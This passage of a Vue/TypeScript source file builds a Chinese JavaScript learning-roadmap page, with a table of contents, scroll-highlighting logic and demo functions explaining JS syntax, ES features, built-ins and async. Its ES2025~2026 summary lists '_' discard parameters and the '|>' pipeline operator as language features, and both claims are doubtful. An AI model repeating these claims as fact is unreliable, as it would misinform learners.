 *   │  └──────────────────────────────────────────────────┘ │
 *   └──────────────────────────────────────────────────────┘
 */

/* ─── 学习目标 ───
 *
 * 通过这两个项目，你将掌握：
 *
 * ✅ 前端：
 *   1. 从零搭建 Vite + TS7 项目
 *   2. 手写哈希路由（理解 SPA 原理，不依赖 vue-router）
 *   3. 封装统一请求模块（axios 拦截器 + 错误处理）
 *   4. 手写表格 / 分页 / 弹窗组件（理解组件化设计）
 *   5. Token 过期自动刷新 + 权限控制
 *   6. 全局 Loading 和错误统一处理
 *
 * ✅ 后端：
 *   1. 原生 Node.js http 模块搭建 HTTP Server
 *   2. 手写路由分发（理解 Express/Koa 底层原理）
 *   3. 请求体解析（JSON / URL-encoded）
 *   4. JSON 文件 CRUD（理解数据库抽象层）
 *   5. CORS 跨域处理（理解浏览器同源策略）
 *   6. JWT 登录鉴权中间件
 *   7. 统一响应格式设计
 */

/*
 * ═══════════════════════════════════════════════════════════════
 *  项目运行说明
 * ═══════════════════════════════════════════════════════════════
 *
 * ─── 第一步：启动后端服务 ───
 *
 *   cd server
 *   node server.js
 *
 *   服务启动在 http://localhost:3456
 *   接口列表：
 *     POST   /api/login         → 登录（返回 JWT token）
 *     GET    /api/users         → 获取用户列表（需 token）
 *     POST   /api/users         → 新增用户
 *     PUT    /api/users/:id     → 更新用户
 *     DELETE /api/users/:id     → 删除用户
 *     GET    /api/products      → 获取产品列表（需 token）
 *     POST   /api/products      → 新增产品
 *     PUT    /api/products/:id  → 更新产品
 *     DELETE /api/products/:id  → 删除产品
 *
 * ─── 第二步：启动前端开发服务器 ───
 *
 *   cd client
 *   npm install
 *   npm run dev
 *
 *   前端开发服务器启动在 http://localhost:5173
 *   Vite 会自动代理 /api 请求到 http://localhost:3456
 *
 * ─── 第三步：体验完整流程 ───
 *
 *   1. 打开 http://localhost:5173 → 自动跳转登录页
 *   2. 输入账号 admin / 密码 123456 → 登录成功
 *   3. 进入 Dashboard → 查看统计数据
 *   4. 点击「用户管理」→ 表格展示 + 分页 + 增删改查
 *   5. 点击「产品管理」→ 同理
 *   6. 观察请求拦截器自动添加 Authorization header
 *   7. Token 过期后自动跳回登录页
 *
 * ═══════════════════════════════════════════════════════════════
 *  项目打包构建
 * ═══════════════════════════════════════════════════════════════
 *
 * ─── 前端打包 ───
 *
 *   cd client
 *   npm run build
 *
 *   输出目录：client/dist/
 *   包含：index.html + assets/ (JS/CSS 带 hash)
 *
 *   Vite 默认配置已包含：
 *   · Tree Shaking (自动移除未用代码)
 *   · Code Splitting (路由级代码分割)
 *   · CSS 提取并压缩
 *   · 资源文件名 hash (缓存策略)
 *
 * ─── 生产部署方案 ───
 *
 *   方案 A：前端 Nginx + 后端 Node
 *   ┌─────────────────────────────────────────────────┐
 *   │  Nginx (80端口)                                  │
 *   │  · /api/*  → 反向代理到 localhost:3456 (Node)    │
 *   │  · /*      → 返回 client/dist/index.html (SPA)  │
 *   └─────────────────────────────────────────────────┘
 *
 *   方案 B：纯 Node.js 托管（学习用途）
 *   后端 server.js 增加静态文件服务，一并托管前端 dist/
 *
 *   方案 C：Docker 部署
 *   docker-compose.yml 定义 nginx + node 两个 service
 *
 * ═══════════════════════════════════════════════════════════════
 *  完整项目代码（带注释，可供深入学习）
 * ═══════════════════════════════════════════════════════════════
 *
 * 📌 客户端完整代码：
 *    http://localhost:3000/project/enterprise-admin
 *    包含：项目结构、完整组件源码、请求封装、路由实现
 *
 * 📌 服务端完整代码：
 *    http://localhost:3000/project/node-api-server
 *    包含：路由分发、中间件链、JSON文件CRUD、JWT鉴权
 */

console.log('✅ 阶段13 全栈实战项目 — 终极验收完成')
console.log('📌 访问 http://localhost:3000/project/enterprise-admin 查看前端代码')
console.log('📌 访问 http://localhost:3000/project/node-api-server 查看后端代码')`

// ==================== 目录（TOC）数据 ====================
interface TocItem {
  id: string
  label: string
  level: number
  children?: TocItem[]
}

const tocData: TocItem[] = [
  { id: 'toc-overview', label: '阶段概览', level: 1 },
  {
    id: 'toc-stage-1', label: '阶段 1：前置基础', level: 1, children: [
      {
        id: 'toc-s1-1', label: '1.1 通用计算机知识', level: 2, children: [
          { id: 'toc-s1-1-1', label: '① 程序 & 语言分类', level: 3 },
          { id: 'toc-s1-1-2', label: '② JS 起源 & 运行载体', level: 3 },
          { id: 'toc-s1-1-3', label: '③ 前端三剑客', level: 3 },
          { id: 'toc-s1-1-4', label: '④ 三种书写位置', level: 3 },
          { id: 'toc-s1-1-5', label: '⑤ script 加载属性', level: 3 },
          { id: 'toc-s1-1-6', label: '⑥ 开发工具', level: 3 },
        ],
      },
      {
        id: 'toc-s1-2', label: '1.2 JS 运行基础概念', level: 2, children: [
          { id: 'toc-s1-2-1', label: '① 输出方式', level: 3 },
          { id: 'toc-s1-2-2', label: '② 注释规范', level: 3 },
          { id: 'toc-s1-2-3', label: '③ 分号规则', level: 3 },
          { id: 'toc-s1-2-4', label: '④ 命名规则', level: 3 },
          { id: 'toc-s1-2-5', label: '⑤ 保留关键字', level: 3 },
          { id: 'toc-s1-2-p', label: '🛠 配套练习', level: 3 },
        ],
      },
    ],
  },
  {
    id: 'toc-stage-2', label: '阶段 2：JS 基础语法 ★', level: 1, children: [
      { id: 'toc-s2-1', label: '2.1 变量声明 & 类型检测', level: 2 },
      { id: 'toc-s2-2', label: '2.2 运算符全集', level: 2 },
      { id: 'toc-s2-3', label: '2.3 流程控制', level: 2 },
      { id: 'toc-s2-4', label: '2.4 数组基础', level: 2 },
      { id: 'toc-s2-5', label: '2.5 对象基础', level: 2 },
      { id: 'toc-s2-6', label: '2.6 函数基础', level: 2 },
      { id: 'toc-s2-practice', label: '🛠 配套实操', level: 2 },
    ],
  },
  {
    id: 'toc-stage-3', label: '阶段 3：ES5 语法体系', level: 1, children: [
      { id: 'toc-s3-1', label: '3.1 use strict 严格模式', level: 2 },
      { id: 'toc-s3-2', label: '3.2 数组高阶方法', level: 2 },
      { id: 'toc-s3-3', label: '3.3 JSON 序列化', level: 2 },
      { id: 'toc-s3-4', label: '3.4 Object.defineProperty', level: 2 },
      { id: 'toc-s3-5', label: '3.5 对象工具方法', level: 2 },
      { id: 'toc-s3-6', label: '3.6 数组其他方法', level: 2 },
      { id: 'toc-s3-practice', label: '🛠 配套实操', level: 2 },
    ],
  },
  {
    id: 'toc-stage-4', label: '阶段 4：ES2015~2026 特性 ★', level: 1, children: [
      { id: 'toc-s4-1', label: '4.1 ⭐ ES2015 里程碑', level: 2 },
      { id: 'toc-s4-2', label: '4.2 ES2016', level: 2 },
      { id: 'toc-s4-3', label: '4.3 ES2017', level: 2 },
      { id: 'toc-s4-4', label: '4.4 ES2018', level: 2 },
      { id: 'toc-s4-5', label: '4.5 ES2019', level: 2 },
      { id: 'toc-s4-6', label: '4.6 ⭐ ES2020 详解', level: 2 },
      { id: 'toc-s4-7', label: '4.7 ES2021 详解', level: 2 },
      { id: 'toc-s4-8', label: '4.8 ES2022 详解', level: 2 },
      { id: 'toc-s4-9', label: '4.9 ES2023 详解', level: 2 },
      { id: 'toc-s4-10', label: '4.10 ES2024 详解', level: 2 },
      { id: 'toc-s4-11', label: '4.11 ES2025 详解', level: 2 },
      { id: 'toc-s4-12', label: '4.12 ES2026 详解', level: 2 },
      { id: 'toc-s4-practice', label: '🛠 配套实操', level: 2 },
      { id: 'toc-s4-meta', label: '🏁 ES全阶段配套任务', level: 2 },
    ],
  },
  {
    id: 'toc-stage-5', label: '阶段 5：内置对象深度', level: 1, children: [
      { id: 'toc-s5-1', label: '5.1 String 不可变', level: 2 },
      { id: 'toc-s5-2', label: '5.2 Number & Math', level: 2 },
      { id: 'toc-s5-3', label: '5.3 Date → Temporal', level: 2 },
      { id: 'toc-s5-4', label: '5.4 Array 完整方法', level: 2 },
      { id: 'toc-s5-5', label: '5.5 Object 属性控制', level: 2 },
      { id: 'toc-s5-6', label: '5.6 RegExp 正则', level: 2 },
      { id: 'toc-s5-7', label: '5.7 Set/Map/Weak*', level: 2 },
      { id: 'toc-s5-practice', label: '🛠 配套实操', level: 2 },
    ],
  },
  {
    id: 'toc-stage-6', label: '阶段 6：异步体系 ★', level: 1, children: [
      { id: 'toc-s6-1', label: '6.1 异步根源：单线程', level: 2 },
      { id: 'toc-s6-2', label: '6.2 回调函数 Callback', level: 2 },
      { id: 'toc-s6-3', label: '6.3 Promise 详解', level: 2 },
      { id: 'toc-s6-4', label: '6.4 Generator + co', level: 2 },
      { id: 'toc-s6-5', label: '6.5 async/await 终极方案', level: 2 },
      { id: 'toc-s6-6', label: '6.6 浏览器异步 API', level: 2 },
      { id: 'toc-s6-7', label: '6.7 Node.js 异步 API', level: 2 },
      { id: 'toc-s6-8', label: '6.8 异步并发控制', level: 2 },
      { id: 'toc-s6-practice', label: '🛠 配套实操', level: 2 },
    ],
  },
  {
    id: 'toc-stage-7', label: '阶段 7：BOM/DOM + Node', level: 1, children: [
      { id: 'toc-s7-1', label: '7.1 DOM 完全指南 ★', level: 2 },
      { id: 'toc-s7-2', label: '7.2 BOM 核心 API', level: 2 },
      { id: 'toc-s7-3', label: '7.3 Node.js 核心', level: 2 },
      { id: 'toc-s7-practice', label: '🛠 配套实操', level: 2 },
    ],
  },
  {
    id: 'toc-stage-8', label: '阶段 8：底层核心原理 ★', level: 1, children: [
      { id: 'toc-s8-1', label: '8.1 执行上下文 EC', level: 2 },
      { id: 'toc-s8-2', label: '8.2 作用域链', level: 2 },
      { id: 'toc-s8-3', label: '8.3 闭包 Closure ★', level: 2 },
      { id: 'toc-s8-4', label: '8.4 this 五大场景 ★', level: 2 },
      { id: 'toc-s8-5', label: '8.5 原型链 ★', level: 2 },
      { id: 'toc-s8-6', label: '8.6 内存 & GC', level: 2 },
      { id: 'toc-s8-7', label: '8.7 Event Loop ★', level: 2 },
      { id: 'toc-s8-practice', label: '🛠 配套实操', level: 2 },
    ],
  },
  {
    id: 'toc-stage-9', label: '阶段 9：JS 弱类型痛点补齐 → TS 7 衔接 ★', level: 1, children: [
      { id: 'toc-s9-1', label: '9.1 TS 基础类型体系', level: 2 },
      { id: 'toc-s9-2', label: '9.2 interface/type/函数约束', level: 2 },
      { id: 'toc-s9-3', label: '9.3 泛型 & 工具类型', level: 2 },
      { id: 'toc-s9-4', label: '9.4 类/抽象类/装饰器', level: 2 },
      { id: 'toc-s9-5', label: '9.5 TS7 特性 & 工程配置', level: 2 },
      { id: 'toc-s9-6', label: '9.6 JS→TS 迁移 & 封装实战', level: 2 },
      { id: 'toc-s9-practice', label: '🛠 配套实操', level: 2 },
    ],
  },
  {
    id: 'toc-stage-10', label: '阶段 10：手写API & 模式 & 响应式', level: 1, children: [
      { id: 'toc-s10-1', label: '10.1 手写原生JS方法 ★', level: 2 },
      { id: 'toc-s10-2', label: '10.2 六种设计模式', level: 2 },
      { id: 'toc-s10-3', label: '10.3 响应式原理（Vue前置）★', level: 2 },
    ],
  },
  {
    id: 'toc-stage-11', label: '阶段 11：工程化体系', level: 1, children: [
      { id: 'toc-s11-1', label: '11.1 模块化发展史', level: 2 },
      { id: 'toc-s11-2', label: '11.2 Git 版本管理规范', level: 2 },
      { id: 'toc-s11-3', label: '11.3 Vite 构建工具', level: 2 },
      { id: 'toc-s11-4', label: '11.4 ESLint + Prettier', level: 2 },
      { id: 'toc-s11-5', label: '11.5 单元测试（Vitest）', level: 2 },
      { id: 'toc-s11-6', label: '11.6 浏览器兼容处理', level: 2 },
    ],
  },
  {
    id: 'toc-stage-12', label: '阶段 12：性能优化 & 安全', level: 1, children: [
      { id: 'toc-s12-1', label: '12.1 代码层面优化', level: 2 },
      { id: 'toc-s12-2', label: '12.2 内存优化', level: 2 },
      { id: 'toc-s12-3', label: '12.3 网络优化', level: 2 },
      { id: 'toc-s12-4', label: '12.4 JS 安全问题', level: 2 },
    ],
  },
  { id: 'toc-stage-13', label: '阶段 13：全栈实战 ★', level: 1 },
  { id: 'toc-summary', label: '🏆 收获总结', level: 1 },
]

// 默认全部展开
const expandedIds = reactive(new Set<string>())
function initExpanded() {
  tocData.forEach(item => {
    expandedIds.add(item.id)
    item.children?.forEach(c => {
      expandedIds.add(c.id)
      c.children?.forEach(cc => expandedIds.add(cc.id))
    })
  })
}
initExpanded()

function toggleToc(id: string) {
  if (expandedIds.has(id)) expandedIds.delete(id)
  else expandedIds.add(id)
}

// 侧边栏整体显隐
const tocSidebarVisible = ref(true)
function toggleTocSidebar() {
  tocSidebarVisible.value = !tocSidebarVisible.value
}

// ==================== 滚动监听（IntersectionObserver + scroll 兜底） ====================
const activeId = ref('toc-overview')
let observer: IntersectionObserver | null = null
let allObservedEls: HTMLElement[] = []  // 缓存所有被观察的 DOM 节点

function idFromTocId(tocId: string): string {
  // 父级节点映射到第一个子节
  if (tocId === 'toc-stage-1') return 's1-1'
  if (tocId === 'toc-stage-2') return 's2-1'
  if (tocId === 'toc-stage-3') return 's3-1'
  if (tocId === 'toc-stage-4') return 's4-1'
  if (tocId === 'toc-stage-5') return 's5-1'
  if (tocId === 'toc-stage-6') return 's6-1'
  if (tocId === 'toc-stage-7') return 's7-1'
  if (tocId === 'toc-stage-8') return 's8-1'
  if (tocId === 'toc-stage-9') return 's9-1'
  if (tocId === 'toc-stage-10') return 's10-1'
  if (tocId === 'toc-stage-11') return 's11-1'
  if (tocId === 'toc-stage-12') return 's12-1'
  if (tocId === 'toc-stage-13') return 's13-1'
  if (tocId === 'toc-s13-client') return 'project-enterprise-admin'
  if (tocId === 'toc-s13-server') return 'project-node-api-server'
  return tocId.replace('toc-', '')
}

/** 从已观察的所有元素中算出当前应该高亮的 TOC id */
function computeActiveFromScroll(): string | null {
  if (allObservedEls.length === 0) return null
  const navHeight = 80  // 顶部导航栏高度
  // 遍历找「顶部刚好滚过导航栏」的那个元素
  for (let i = allObservedEls.length - 1; i >= 0; i--) {
    const rect = allObservedEls[i].getBoundingClientRect()
    if (rect.top <= navHeight + 10) {
      return 'toc-' + allObservedEls[i].id
    }
  }
  // 所有元素都在导航栏下方 → 高亮第一个
  return 'toc-' + allObservedEls[0].id
}

onMounted(() => {
  allObservedEls = tocData.flatMap(item => {
    const allIds: string[] = [idFromTocId(item.id)]
    if (item.children) {
      item.children.forEach(c => {
        allIds.push(idFromTocId(c.id))
        c.children?.forEach(cc => allIds.push(idFromTocId(cc.id)))
      })
    }
    return allIds
  }).map(id => document.getElementById(id)).filter(Boolean) as HTMLElement[]

  // ===== IntersectionObserver：高亮正在"进入视野"的节 =====
  observer = new IntersectionObserver(
    entries => {
      const visible = entries
        .filter(e => e.isIntersecting)
        .sort((a, b) => a.boundingClientRect.top - b.boundingClientRect.top)
      if (visible.length > 0) {
        activeId.value = 'toc-' + visible[0].target.id
      } else {
        // IO 认为没有元素在观察区内（快速滚动/末尾区域）→ scroll 兜底
        const fallback = computeActiveFromScroll()
        if (fallback) activeId.value = fallback
      }
    },
    // rootMargin: 上边缩进 -80px 让出导航栏, 下边缩进 -35% (可视区上半约 65% 即触发)
    { rootMargin: '-80px 0px -35% 0px', threshold: 0 }
  )

  allObservedEls.forEach(el => observer!.observe(el))
})

onBeforeUnmount(() => {
  observer?.disconnect()
})

function scrollToSection(tocId: string) {
  const id = idFromTocId(tocId)
  const el = document.getElementById(id)
  if (el) {
    el.scrollIntoView({ behavior: 'smooth', block: 'start' })
  }
}

// ==================== 阶段 2：JS 基础语法 Demo ====================

// 2.1: var/let/const + 类型检测
const demoVarLetConst = ref('')
function runVarLetConst() {
  // var 有变量提升
  const lines: string[] = ['【var vs let vs const 三大区别】\n']

  // 1. 块级作用域
  lines.push('1. 块级作用域：')
  {
    var a = 'var在块外可见'
    const b = 'const在块内'
    lines.push(`   var a 在块外: "${a}"`)
  }
  // b 这里不可访问
  lines.push('   const b 块外报错 ReferenceError（TDZ）')
  lines.push('')

  // 2. 变量提升
  lines.push('2. 变量提升（hoisting）：')
  lines.push('   console.log(x); var x = 1 → undefined（声明提升了）')
  lines.push('   console.log(y); let y = 1 → ReferenceError（TDZ暂死区）')
  lines.push('')

  // 3. 重复声明
  lines.push('3. 重复声明：')
  lines.push('   var a=1; var a=2 ✅ 允许（坑！）')
  lines.push('   let b=1; let b=2 ❌ 禁止')
  lines.push('')

  // 4. typeof 类型检测
  const v1 = 'hello' as const
  const v2 = 42 as const
  const v3 = true as const
  const v4 = null
  const v5 = undefined
  const v6 = Symbol('id')
  const v7 = 123n as const
  lines.push('4. typeof 检测：')
  lines.push(`   "${v1}" → ${typeof v1}, ${v2} → ${typeof v2}, true → ${typeof v3}`)
  lines.push(`   null → "${typeof v4}"（⚠️ 历史bug！）`)
  lines.push(`   undefined → "${typeof v5}", Symbol() → "${typeof v6}"`)
  lines.push(`   123n → "${typeof v7}", [] → "${typeof []}", {} → "${typeof {}}"`)

  // 5. 6大假值
  lines.push('')
  lines.push('5. JS 6大假值（Falsy）：')
  const falsy = [false, 0, '', null, undefined, NaN] as const
  falsy.forEach(v => lines.push(`   Boolean(${JSON.stringify(v)}) = ${Boolean(v)}`))

  demoVarLetConst.value = lines.join('\n')
}

// 2.2: 运算符全集
const demoOperators = ref('')
function runOperators() {
  const lines: string[] = ['【运算符全解】\n']

  // 算术
  lines.push('─ 算术运算符 ─')
  lines.push(`  5 % 2 = ${5 % 2}（取余）, 2 ** 3 = ${2 ** 3}（幂运算）`)
  let i = 1
  lines.push(`  let i=1; ++i = ${++i}(前置), i++ = ${i++}(后置), i=${i}`)
  lines.push('')

  // 比较——严格相等 vs 宽松相等
  lines.push('─ 比较运算符（=== vs ==）─')
  lines.push(`  0 == false  → ${0 as any == false}（⚠️ 宽松相等有隐式转换）`)
  lines.push(`  0 === false → ${0 as any === false}（✅ 严格相等，类型不同）`)
  lines.push(`  null == undefined → ${null == undefined}（特殊规则）`)
  lines.push(`  NaN === NaN → false（⚠️ NaN 不等于任何值，包括自己！）`)
  lines.push('')

  // 逻辑——短路
  lines.push('─ 逻辑运算符（&& || ?? 短路）─')
  const getName = () => '张三'
  lines.push(`  false && '不执行' → ${false && '不执行'}`)
  lines.push(`  'hello' || getName() → hello（getName 没被执行）`)
  lines.push(`  0 ?? 10 → 0（??只认null/undefined，0会保留）`)
  lines.push(`  0 || 10 → ${0 || 10}（|| 把0当假值）`)
  lines.push('')

  // 位运算
  lines.push('─ 位运算符 ─')
  lines.push(`  5 & 3 = ${5 & 3}（按位与）, 5 | 3 = ${5 | 3}（按位或）`)
  lines.push(`  5 << 1 = ${5 << 1}（左移1位=乘2）, 8 >> 1 = ${8 >> 1}（右移1位=除2）`)
  lines.push(`  ~~3.7 = ${~~3.7}（双非取整，比Math.floor快）`)
  lines.push('')

  // 优先级
  lines.push('─ 运算优先级（从高到低）─')
  lines.push('  括号() > 一元(! ++ --) > 算术(* / %) > 算术(+ -)')
  lines.push('  > 比较(> <) > 逻辑(&&) > 逻辑(||) > 赋值(=)')

  demoOperators.value = lines.join('\n')
}

// 2.3: 流程控制
const demoControlFlow = ref('')
function runControlFlow() {
  const lines: string[] = ['【流程控制】\n']

  // switch 穿透
  const day: number = 3
  let dayName = ''
  switch (day) {
    case 1: dayName = '周一'; break
    case 2: dayName = '周二'; break
    case 3: dayName = '周三'; break
    // 缺少 break 会穿透！
    default: if (!dayName) dayName = '未知'
  }
  lines.push(`switch(3) → "${dayName}"`)
  lines.push('')

  // 循环 + break label
  lines.push('label 跳出多层循环：')
  let found = ''
  outer: for (let x = 0; x < 3; x++) {
    for (let y = 0; y < 3; y++) {
      if (x === 1 && y === 2) { found = `(${x},${y})`; break outer }
    }
  }
  lines.push(`  break outer 跳出双层循环，找到 ${found}`)
  lines.push('')

  // do...while
  lines.push('do...while vs while：')
  let doCount = 0
  do { doCount++ } while (false)
  lines.push(`  do{...}while(false) 执行了 ${doCount} 次（至少执行一次）`)

  demoControlFlow.value = lines.join('\n')
}

// 2.4 & 2.5: 数组 + 对象基础
const demoArrObj = ref('')
function runArrObj() {
  const lines: string[] = ['【数组 & 对象基础操作】\n']

  // 数组
  const arr = ['a', 'b', 'c'] as (string | number)[]
  lines.push('─ 数组 ─')
  lines.push(`  [${arr}] length=${arr.length}（可写）`)
  arr.length = 2
  lines.push(`  arr.length=2 → [${arr}]（截断了！）`)
  arr.push('x', 'y'); lines.push(`  push: [${arr}]`)
  arr.pop(); lines.push(`  pop: [${arr}]`)
  arr.unshift('0'); lines.push(`  unshift: [${arr}]`)
  arr.shift(); lines.push(`  shift: [${arr}]`)
  const sliced = arr.slice(0, 1); lines.push(`  slice(0,1): [${sliced}]（不改变原数组）`)
  arr.splice(0, 1, 'NEW'); lines.push(`  splice(0,1,'NEW'): [${arr}]（原位修改）\n`)

  // 对象
  const user = { name: '张三', age: 28 }
  lines.push('─ 对象 ─')
  lines.push(`  点号: user.name = "${user.name}"`)
  const key = 'name'
  lines.push(`  方括号: user['${key}'] = "${(user as Record<string, unknown>)[key]}"（动态属性）`)
  delete (user as { age?: number }).age
  lines.push(`  delete user.age → ${JSON.stringify(user)}`)
  lines.push(`  'name' in user: ${'name' in user}`)

  demoArrObj.value = lines.join('\n')
}

// 2.6: 函数基础
const demoFunctions = ref('')
function runFunctions() {
  const lines: string[] = ['【函数——JS 一等公民】\n']

  // 声明方式
  // function declaration is hoisted
  function add(a: number, b: number): number { return a + b }
  const subtract = function (a: number, b: number): number { return a - b }
  const multiply = (a: number, b: number): number => a * b

  lines.push('─ 三种声明 ─')
  lines.push(`  function声明: add(3,2)=${add(3, 2)}`)
  lines.push(`  函数表达式: subtract(5,2)=${subtract(5, 2)}`)
  lines.push(`  箭头函数: multiply(4,3)=${multiply(4, 3)}`)

  // 默认参数 + rest
  const greet = (name = '游客', ...hobbies: string[]) =>
    `你好${name}！爱好：${hobbies.join(', ') || '无'}`
  lines.push(`\n─ 默认参数 + rest ─`)
  lines.push(`  greet() → "${greet()}"`)
  lines.push(`  greet('小明','编程','篮球') → "${greet('小明', '编程', '篮球')}"`)

  // IIFE
  const result = (function (x: number) { return x * 2 })(21)
  lines.push(`\n─ IIFE 立即执行 ─`)
  lines.push(`  (function(x){return x*2})(21) = ${result}`)

  // 箭头函数 this
  lines.push(`\n─ 箭头函数 this ─`)
  lines.push(`  箭头函数没有自己的 this，继承外层词法 this`)
  lines.push(`  ❌ 不可用作构造函数（new 会报错）`)
  lines.push(`  ❌ 没有 arguments 对象（用 ...rest 代替）`)

  demoFunctions.value = lines.join('\n')
}

// ==================== 阶段 3：ES5 完整语法 Demo ====================
const demoES5 = ref('')
function runES5() {
  const lines: string[] = ['【ES5 核心方法 & 严格模式】\n']

  // 严格模式说明
  lines.push('─ use strict 严格模式 ─')
  lines.push('  "use strict" 放在文件/函数顶部')
  lines.push('  ① 禁止隐式全局变量')
  lines.push('  ② 禁止删除变量/函数')
  lines.push('  ③ this 不再指向 window（而是 undefined）')
  lines.push('  ④ arguments 不可被重新赋值\n')

  // ES5 数组高阶方法
  const nums = [1, 2, 3, 4, 5]
  lines.push('─ ES5 数组高阶方法 ─')
  lines.push(`  原始: [${nums}]\n`)
  // forEach
  const forEachOut: string[] = []
  nums.forEach((n, i) => forEachOut.push(`${i}:${n}`))
  lines.push(`  forEach: [${forEachOut.join(', ')}]（遍历，无返回值）`)
  // map
  lines.push(`  map(*2): [${nums.map(n => n * 2)}]`)
  // filter
  lines.push(`  filter(>2): [${nums.filter(n => n > 2)}]`)
  // some / every
  lines.push(`  some(>3): ${nums.some(n => n > 3)}, every(>0): ${nums.every(n => n > 0)}`)
  // reduce
  const sum = nums.reduce((acc, n) => acc + n, 0)
  lines.push(`  reduce(和): ${sum}, reduceRight(和): ${nums.reduceRight((a, n) => a + n, 0)}`)

  // JSON
  lines.push('\n─ JSON ─')
  const obj = { name: '李四', age: 30, hobbies: ['读书'] }
  const json = JSON.stringify(obj, null, 2)
  lines.push(`  JSON.stringify: ${json.replace(/\n/g, ' ')}`)
  lines.push(`  JSON.parse: ${(JSON.parse(json) as { name: string }).name}`)

  // Object.defineProperty
  lines.push('\n─ Object.defineProperty ─')
  const product = {} as { price?: number }
  Object.defineProperty(product, 'price', {
    value: 99,
    writable: false,
    enumerable: true,
  })
  lines.push(`  price=${product.price}, writable=false 不可改`)

  demoES5.value = lines.join('\n')
}

// ==================== 阶段 4：ES2015~ES2026 特性 Demo ====================
const demoESModern = ref('')
function runESModern() {
  const lines: string[] = ['【ES2015~ES2026 关键特性速览】\n']

  // ES2015 模板字符串/解构/展开
  lines.push('─ ES2015（ES6）里程碑 ─')
  const [a, b, ...rest] = [1, 2, 3, 4, 5]
  lines.push(`  数组解构: [1,2,3,4,5] → a=${a}, b=${b}, rest=[${rest}]`)
  const { x, ...others } = { x: 1, y: 2, z: 3 }
  lines.push(`  对象解构: {x, y, z} → x=${x}, others=${JSON.stringify(others)}`)
  const s = new Set([1, 2, 2, 3])
  lines.push(`  Set去重: new Set([1,2,2,3]) → [${[...s]}]`)
  const m = new Map([['key', 'value']])
  lines.push(`  Map: new Map([['key','value']]) → size=${m.size}`)

  // ES2017 async
  lines.push('\n─ ES2017 async/await ─')
  lines.push('  async function fn() { await promise }')
  lines.push('  基于 Promise 的语法糖，让异步代码像同步')

  // ES2020 可选链 + 空值合并
  lines.push('\n─ ES2020 ─')
  lines.push('  可选链: obj?.prop?.sub（安全访问）')
  lines.push('  空值合并: value ?? default（只认 null/undefined）')
  lines.push('  BigInt: 9007199254740993n')
  lines.push('  globalThis: 统一全局对象')

  // ES2021~2024
  lines.push('\n─ ES2021~2024 ─')
  let score = 0; score ||= 60
  lines.push(`  ||= : let score=0; score ||= 60 → ${score}`)
  lines.push('  #私有字段: class { #secret }（真正私有）')
  lines.push('  toSorted/toReversed/toSpliced/with: 不可变数组方法')
  lines.push('  Object.groupBy: 数组一键分组')
  lines.push('  Promise.withResolvers: 简化 Promise 创建')

  // ES2025~2026
  lines.push('\n─ ES2025~2026 最新 ─')
  lines.push('  |> 管道运算符: data |> fn1 |> fn2（链式简化）')
  lines.push('  可弃参数 _: arr.map((_, i) => i)（占位不用）')
  lines.push('  Temporal API: 彻底替代 Date（时区/日期计算）')
  lines.push('  Iterator 工具: .map/.filter/.take/.drop')

  demoESModern.value = lines.join('\n')
}

// ==================== 阶段 5：内置对象 Demo ====================
const demoBuiltins = ref('')
function runBuiltins() {
  const lines: string[] = ['【内置对象深度解析】\n']

  // String
  lines.push('─ String ─')
  const str = '  Hello World  '
  lines.push(`  "${str}"`)
  lines.push(`  trim(): "${str.trim()}", startsWith('  He'): ${str.startsWith('  He')}`)
  lines.push(`  includes('World'): ${str.includes('World')}`)
  lines.push(`  replace('World','JS'): "${str.replace('World', 'JS')}"`)
  lines.push(`  split(' '): [${str.trim().split(' ').map(s => `"${s}"`).join(', ')}]`)

  // Number & Math
  lines.push('\n─ Number & Math ─')
  lines.push(`  0.1 + 0.2 = ${0.1 + 0.2}（⚠️ 浮点数精度问题）`)
  lines.push(`  修复: (0.1*10 + 0.2*10)/10 = ${(0.1 * 10 + 0.2 * 10) / 10}`)
  lines.push(`  Math.round(3.5)=${Math.round(3.5)}, Math.floor(3.9)=${Math.floor(3.9)}`)
  lines.push(`  Math.random: ${Math.random().toFixed(4)}（每次不同）`)

  // RegExp
  lines.push('\n─ RegExp 正则 ─')
  const emailRegex = /^[\w.-]+@[\w.-]+\.\w+$/
  lines.push(`  /^[\\w.-]+@[\\w.-]+\\.\\w+$/`)
  lines.push(`  test('a@b.com'): ${emailRegex.test('a@b.com')}`)
  lines.push(`  test('invalid'): ${emailRegex.test('invalid')}`)
  const phoneStr = '我的手机是13812345678, 还有一个15987654321'
  lines.push(`  提取手机号: "${phoneStr.match(/\d{11}/g)?.join(', ')}"`)

  // 深浅拷贝
  lines.push('\n─ 深浅拷贝 ─')
  const orig = { a: 1, b: { c: 2 } }
  const shallow = { ...orig }
  const deep = JSON.parse(JSON.stringify(orig))
  shallow.b.c = 999
  lines.push(`  浅拷贝 {...obj}: orig.b.c 也变成了 ${orig.b.c}（⚠️ 引用共享）`)
  lines.push(`  深拷贝 JSON方法: deep.b.c 仍是 ${deep.b.c}（独立副本）`)

  demoBuiltins.value = lines.join('\n')
}

// ==================== 阶段 6：异步体系 Demo ====================
const demoAsync = ref('等待中...')

function runPromise() {
  demoAsync.value = '⏳ 创建 Promise...'
  new Promise<string>((resolve, reject) => {
    setTimeout(() => {
      if (Math.random() > 0.2) resolve('✅ 数据获取成功')
      else reject(new Error('网络超时'))
    }, 800)
  })
    .then(data => { demoAsync.value = data })
    .catch(err => { demoAsync.value = `❌ ${err}` })
}

async function runAsyncAwait() {
  demoAsync.value = '⏳ async/await 执行中...'
  // 模拟并行请求
  const delay = (ms: number) => new Promise(r => setTimeout(r, ms))
  try {
    await delay(500)
    const results = await Promise.all([
      Promise.resolve('用户数据'),
      Promise.resolve('订单数据'),
      Promise.resolve('商品数据'),
    ])
    demoAsync.value = `✅ 并行请求完成：\n${results.map((r, i) => `  [${i + 1}] ${r}`).join('\n')}\n\n💡 async/await 是 Promise 的语法糖\n   try/catch 捕获错误，Promise.all 并行执行`
  } catch {
    demoAsync.value = '❌ 请求失败'
  }
}

// ==================== 阶段 8：底层原理 Demo ====================
const demoCore = ref('')
function runCore() {
  const lines: string[] = ['【JS 底层核心原理】\n']

  // this 指向
  lines.push('─ this 五大场景 ─')
  lines.push('  1. 普通函数 → window | undefined(strict)')
  lines.push('  2. 对象方法 → 调用者 obj')

  const obj = {
    name: '测试',
    fn() { return this.name },
    arrow: () => (undefined as any) // 箭头函数 this = 外层 this
  }
  lines.push(`     eg: {name:'测试', fn(){return this.name}} → "${obj.fn()}"`)
  lines.push('  3. new 构造 → 新实例')
  class Person {
    constructor(public name: string) { }
  }
  lines.push(`     eg: new Person('张三').name → "${new Person('张三').name}"`)
